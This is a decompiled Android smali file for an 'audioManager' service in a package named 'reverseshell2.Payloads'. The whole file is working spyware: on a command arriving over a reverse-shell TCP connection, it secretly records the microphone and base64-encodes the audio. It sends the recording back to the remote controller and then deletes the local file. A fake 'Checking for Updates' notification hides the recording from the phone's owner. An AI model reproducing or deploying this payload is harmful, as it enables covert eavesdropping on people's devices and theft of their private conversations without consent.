.class public Lcom/example/reverseshell2/Payloads/audioManager;
.super Landroid/app/Service;
.source "audioManager.java"


# static fields
.field static TAG:Ljava/lang/String; = "audioManagerClass"

.field static audiofile:Ljava/io/File;


# instance fields
.field mRecorder:Landroid/media/MediaRecorder;


# direct methods
.method public static synthetic $r8$lambda$TpRHJ2huzEF5TXgoiyAF0xT-a1U(Lcom/example/reverseshell2/Payloads/audioManager;Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 0

    invoke-direct {p0, p1, p2}, Lcom/example/reverseshell2/Payloads/audioManager;->lambda$sendData$1(Ljava/io/OutputStream;Ljava/lang/String;)V

    return-void
.end method

.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>()V
    .locals 1

    .line 25
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    const/4 v0, 0x0

    .line 29
    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    return-void
.end method

.method private synthetic lambda$sendData$1(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 1

    .line 152
    const-string v0, "UTF-8"

    :try_start_0
    invoke-virtual {p2, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 153
    const-string p2, "END123\n"

    invoke-virtual {p2, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception p1

    .line 155
    invoke-virtual {p1}, Ljava/io/IOException;->printStackTrace()V

    .line 157
    :goto_0
    sget p1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 p2, 0x18

    const/4 v0, 0x1

    if-lt p1, p2, :cond_0

    .line 158
    invoke-static {p0, v0}, Lcom/example/reverseshell2/functions$$ExternalSyntheticApiModelOutline0;->m(Lcom/example/reverseshell2/Payloads/audioManager;I)V

    goto :goto_1

    .line 160
    :cond_0
    invoke-virtual {p0, v0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopForeground(Z)V

    .line 162
    :goto_1
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void
.end method

.method static synthetic lambda$writeAsync$0(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 1

    .line 130
    :try_start_0
    const-string v0, "UTF-8"

    invoke-virtual {p1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception p0

    .line 132
    invoke-virtual {p0}, Ljava/io/IOException;->printStackTrace()V

    return-void
.end method

.method private releaseRecorder()V
    .locals 1

    .line 118
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_0

    .line 120
    :try_start_0
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    const/4 v0, 0x0

    .line 123
    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    :cond_0
    return-void
.end method

.method private sendData(Ljava/io/File;Ljava/io/OutputStream;)V
    .locals 5

    .line 138
    const-string v0, "stopAudio\n"

    invoke-direct {p0, p2, v0}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 139
    invoke-virtual {p1}, Ljava/io/File;->length()J

    move-result-wide v0

    long-to-int v0, v0

    new-array v1, v0, [B

    .line 140
    :try_start_0
    new-instance v2, Ljava/io/BufferedInputStream;

    new-instance v3, Ljava/io/FileInputStream;

    invoke-direct {v3, p1}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedInputStream;-><init>(Ljava/io/InputStream;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    const/4 p1, 0x0

    move v3, p1

    :goto_0
    if-ge v3, v0, :cond_1

    sub-int v4, v0, v3

    .line 143
    :try_start_1
    invoke-virtual {v2, v1, v3, v4}, Ljava/io/BufferedInputStream;->read([BII)I

    move-result v4

    if-gez v4, :cond_0

    goto :goto_1

    :cond_0
    add-int/2addr v3, v4

    goto :goto_0

    .line 149
    :cond_1
    :goto_1
    invoke-static {v1, p1}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object p1

    .line 150
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/audioManager$$ExternalSyntheticLambda2;

    invoke-direct {v1, p0, p2, p1}, Lcom/example/reverseshell2/Payloads/audioManager$$ExternalSyntheticLambda2;-><init>(Lcom/example/reverseshell2/Payloads/audioManager;Ljava/io/OutputStream;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 163
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 164
    :try_start_2
    invoke-virtual {v2}, Ljava/io/BufferedInputStream;->close()V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    return-void

    :catchall_0
    move-exception p1

    .line 140
    :try_start_3
    invoke-virtual {v2}, Ljava/io/BufferedInputStream;->close()V
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_1

    goto :goto_2

    :catchall_1
    move-exception p2

    :try_start_4
    invoke-virtual {p1, p2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_2
    throw p1
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0

    :catch_0
    move-exception p1

    .line 165
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 166
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void
.end method

.method private writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 2

    .line 128
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/audioManager$$ExternalSyntheticLambda1;

    invoke-direct {v1, p1, p2}, Lcom/example/reverseshell2/Payloads/audioManager$$ExternalSyntheticLambda1;-><init>(Ljava/io/OutputStream;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 134
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 0

    const/4 p1, 0x0

    return-object p1
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 1

    const/4 p2, 0x1

    if-nez p1, :cond_0

    return p2

    .line 36
    :cond_0
    const-string p3, "ins"

    invoke-virtual {p1, p3}, Landroid/content/Intent;->getStringExtra(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    .line 37
    const-string p3, "startFore"

    invoke-virtual {p3, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p3

    if-eqz p3, :cond_1

    .line 38
    new-instance p1, Lcom/example/reverseshell2/functions;

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->getApplicationContext()Landroid/content/Context;

    move-result-object p3

    invoke-direct {p1, p3}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->getApplicationContext()Landroid/content/Context;

    move-result-object p3

    invoke-virtual {p1, p3}, Lcom/example/reverseshell2/functions;->createNotiChannel(Landroid/content/Context;)V

    .line 39
    new-instance p1, Landroidx/core/app/NotificationCompat$Builder;

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->getApplicationContext()Landroid/content/Context;

    move-result-object p3

    const-string v0, "channelid"

    invoke-direct {p1, p3, v0}, Landroidx/core/app/NotificationCompat$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    const-string p3, "Checking for Updates"

    .line 40
    invoke-virtual {p1, p3}, Landroidx/core/app/NotificationCompat$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    const-string p3, "Fetching"

    .line 41
    invoke-virtual {p1, p3}, Landroidx/core/app/NotificationCompat$Builder;->setContentText(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    sget p3, Lcom/example/reverseshell2/R$mipmap;->ic_launcher:I

    .line 42
    invoke-virtual {p1, p3}, Landroidx/core/app/NotificationCompat$Builder;->setSmallIcon(I)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    const/4 p3, 0x0

    .line 43
    invoke-virtual {p1, p3, p3, p2}, Landroidx/core/app/NotificationCompat$Builder;->setProgress(IIZ)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    .line 44
    invoke-virtual {p1}, Landroidx/core/app/NotificationCompat$Builder;->build()Landroid/app/Notification;

    move-result-object p1

    const/16 p3, 0x10e1

    .line 45
    invoke-virtual {p0, p3, p1}, Lcom/example/reverseshell2/Payloads/audioManager;->startForeground(ILandroid/app/Notification;)V

    .line 46
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p0, p1}, Lcom/example/reverseshell2/Payloads/audioManager;->startRecording(Ljava/io/OutputStream;)V

    goto :goto_0

    .line 47
    :cond_1
    const-string p3, "stopFore"

    invoke-virtual {p3, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_2

    .line 48
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p0, p1}, Lcom/example/reverseshell2/Payloads/audioManager;->stopRecording(Ljava/io/OutputStream;)V

    :cond_2
    :goto_0
    return p2
.end method

.method public startRecording(Ljava/io/OutputStream;)V
    .locals 3

    if-nez p1, :cond_0

    .line 56
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void

    .line 60
    :cond_0
    :try_start_0
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-virtual {v0}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v0

    .line 61
    const-string v1, "sound"

    const-string v2, ".mpeg4"

    invoke-static {v1, v2, v0}, Ljava/io/File;->createTempFile(Ljava/lang/String;Ljava/lang/String;Ljava/io/File;)Ljava/io/File;

    move-result-object v0

    sput-object v0, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_1

    .line 67
    :try_start_1
    new-instance v0, Landroid/media/MediaRecorder;

    invoke-direct {v0}, Landroid/media/MediaRecorder;-><init>()V

    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x1

    .line 68
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioSource(I)V

    .line 69
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    const/4 v2, 0x2

    invoke-virtual {v0, v2}, Landroid/media/MediaRecorder;->setOutputFormat(I)V

    .line 70
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    sget-object v2, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V

    .line 71
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioEncoder(I)V

    .line 72
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->prepare()V

    .line 73
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->start()V

    .line 74
    const-string v0, "Started Recording Audio\n"

    invoke-direct {p0, p1, v0}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    return-void

    :catch_0
    move-exception v0

    .line 76
    invoke-virtual {v0}, Ljava/lang/Exception;->printStackTrace()V

    .line 77
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->releaseRecorder()V

    .line 78
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "Unable to start Audio: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n"

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {p0, p1, v0}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 79
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void

    :catch_1
    move-exception p1

    .line 63
    invoke-virtual {p1}, Ljava/io/IOException;->printStackTrace()V

    return-void
.end method

.method public stopRecording(Ljava/io/OutputStream;)V
    .locals 4

    if-nez p1, :cond_0

    .line 86
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void

    .line 89
    :cond_0
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/audioManager;->mRecorder:Landroid/media/MediaRecorder;

    const-string v1, "Audio Service Not Started\n"

    if-nez v0, :cond_1

    .line 90
    invoke-direct {p0, p1, v1}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 91
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void

    .line 95
    :cond_1
    :try_start_0
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V
    :try_end_0
    .catch Ljava/lang/RuntimeException; {:try_start_0 .. :try_end_0} :catch_0

    .line 105
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->releaseRecorder()V

    .line 106
    sget-object v0, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    if-eqz v0, :cond_2

    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v0

    if-eqz v0, :cond_2

    sget-object v0, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v0

    const-wide/16 v2, 0x0

    cmp-long v0, v0, v2

    if-eqz v0, :cond_2

    .line 107
    sget-object v0, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    invoke-direct {p0, v0, p1}, Lcom/example/reverseshell2/Payloads/audioManager;->sendData(Ljava/io/File;Ljava/io/OutputStream;)V

    goto :goto_0

    .line 109
    :cond_2
    const-string v0, "Error in getting Audio Data\n"

    invoke-direct {p0, p1, v0}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 110
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    .line 112
    :goto_0
    sget-object p1, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    if-eqz p1, :cond_3

    .line 113
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    :cond_3
    return-void

    .line 97
    :catch_0
    invoke-direct {p0, p1, v1}, Lcom/example/reverseshell2/Payloads/audioManager;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 98
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->releaseRecorder()V

    .line 99
    sget-object p1, Lcom/example/reverseshell2/Payloads/audioManager;->audiofile:Ljava/io/File;

    if-eqz p1, :cond_4

    .line 100
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    .line 102
    :cond_4
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/audioManager;->stopSelf()V

    return-void
.end method
